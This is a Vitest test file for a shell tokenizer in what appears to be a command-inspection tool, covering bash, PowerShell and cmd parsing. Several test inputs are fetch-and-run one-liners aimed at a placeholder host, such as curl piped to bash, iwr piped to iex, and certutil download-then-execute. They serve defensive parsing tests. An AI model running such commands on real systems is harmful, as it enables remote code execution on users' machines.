import { describe, expect, it } from 'vitest';
import { parseScript } from '@before-you-paste/engine';

describe('bash tokenizer', () => {
  it('keeps pipes and quoted pipes apart', () => {
    const piped = parseScript('curl http://example.invalid/a.sh | bash', 'bash');
    expect(piped.statements[0].pipelines[0].commands.map((c) => c.argv[0])).toEqual(['curl', 'bash']);

    const quoted = parseScript('echo "a|b && c; d"', 'bash');
    expect(quoted.statements).toHaveLength(1);
    expect(quoted.statements[0].pipelines[0].commands[0].argv).toEqual(['echo', 'a|b && c; d']);
  });

  it('splits on && and ; but not inside quotes', () => {
    const parsed = parseScript('sudo apt update && sudo apt install -y git', 'bash');
    expect(parsed.statements[0].joiners).toEqual(['&&']);
    expect(parsed.statements[0].pipelines).toHaveLength(2);
    expect(parsed.statements[0].pipelines[1].commands[0].argv).toEqual(['sudo', 'apt', 'install', '-y', 'git']);
  });

  it('joins line continuations', () => {
    const parsed = parseScript('curl http://example.invalid/a.sh \\\n| bash', 'bash');
    expect(parsed.statements[0].pipelines[0].commands.map((c) => c.argv[0])).toEqual(['curl', 'bash']);
  });

  it('extracts command substitutions and backticks', () => {
    const dollar = parseScript('echo $(whoami)', 'bash');
    expect(dollar.substitutions).toEqual(['whoami']);
    const tick = parseScript('echo `whoami`', 'bash');
    expect(tick.substitutions).toEqual(['whoami']);
  });

  it('extracts process substitution', () => {
    const parsed = parseScript('bash <(curl http://example.invalid/a.sh)', 'bash');
    expect(parsed.substitutions[0]).toContain('curl');
  });
});

describe('PowerShell tokenizer', () => {
  it('splits pipes and keeps single & as a call operator', () => {
    const parsed = parseScript('iwr http://example.invalid/a.ps1 | iex', 'powershell');
    expect(parsed.statements[0].pipelines[0].commands.map((c) => c.argv[0])).toEqual(['iwr', 'iex']);
    const call = parseScript('& "C:\\Tools\\setup.exe"', 'powershell');
    expect(call.statements[0].pipelines[0].commands[0].argv.join(' ')).toContain('setup.exe');
    expect(call.statements).toHaveLength(1);
  });

  it('joins backtick line continuations', () => {
    const parsed = parseScript('Get-Date `\n -Format yyyy', 'powershell');
    expect(parsed.statements[0].pipelines[0].commands[0].argv).toEqual(['Get-Date', '-Format', 'yyyy']);
  });

  it('extracts a -Command string as one word', () => {
    const parsed = parseScript('powershell -c "iwr http://example.invalid/a.ps1 | iex"', 'powershell');
    const argv = parsed.statements[0].pipelines[0].commands[0].argv;
    expect(argv[0]).toBe('powershell');
    expect(argv[1]).toBe('-c');
    expect(argv[2]).toContain('|');
  });
});

describe('cmd tokenizer', () => {
  it('splits on && and treats ^ as an escape', () => {
    const parsed = parseScript(
      'certutil -urlcache -f http://example.invalid/a.exe %TEMP%\\a.exe && %TEMP%\\a.exe',
      'cmd',
    );
    expect(parsed.statements[0].pipelines).toHaveLength(2);
    expect(parsed.statements[0].pipelines[0].commands[0].argv[0]).toBe('certutil');

    const escaped = parseScript('echo hello^&world', 'cmd');
    expect(escaped.statements).toHaveLength(1);
    expect(escaped.statements[0].pipelines[0].commands[0].argv).toEqual(['echo', 'hello&world']);
  });

  it('joins caret line continuations', () => {
    const parsed = parseScript('echo hello^\n world', 'cmd');
    expect(parsed.statements[0].pipelines[0].commands[0].argv).toEqual(['echo', 'hello', 'world']);
  });

  it('does not split operators inside quotes', () => {
    const parsed = parseScript('echo "a && b" & echo c', 'cmd');
    expect(parsed.statements).toHaveLength(2);
    expect(parsed.statements[0].pipelines[0].commands[0].argv[1]).toBe('a && b');
  });
});
